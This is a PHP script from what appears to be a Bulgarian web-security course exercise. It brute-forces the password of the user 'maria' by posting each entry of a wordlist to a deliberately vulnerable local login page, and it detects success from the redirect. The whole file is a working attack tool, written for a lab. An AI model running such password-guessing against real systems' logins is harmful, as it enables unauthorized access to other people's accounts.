<?php
// Упражнение 2: подбор на парола (brute force).
// Стартира се от командния ред (в XAMPP: C:\xampp\php\php.exe):
//   php attacker/bruteforce.php
// Изпробва паролите от passwords.txt за потребителя TARGET_USERNAME.

if (PHP_SAPI !== 'cli') {
    exit('Стартирайте скрипта от командния ред.');
}

// Адресът на login.php - променете го, ако папката на курса е на друго място
const LOGIN_URL = 'http://localhost/php-course-2025/week-11-php-mysql-smarty-security/vulnerable/login.php';
const TARGET_USERNAME = 'maria';

$passwords = file(__DIR__ . '/passwords.txt', FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);

foreach ($passwords as $attemptNumber => $password) {
    $curl = curl_init(LOGIN_URL);
    curl_setopt_array($curl, [
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query(['username' => TARGET_USERNAME, 'password' => $password]),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HEADER         => true,    // нужни са заглавията - успешният вход пренасочва към index.php
    ]);
    $response = curl_exec($curl);

    if ($response === false) {
        exit('Няма връзка с ' . LOGIN_URL . PHP_EOL);
    }

    if (preg_match('/^Location: index\.php/mi', $response)) {
        printf("Паролата на %s е „%s“ - открита на опит %d.%s", TARGET_USERNAME, $password, $attemptNumber + 1, PHP_EOL);
        exit;
    }
}

echo 'Паролата не е в списъка (' . count($passwords) . ' опита).' . PHP_EOL;
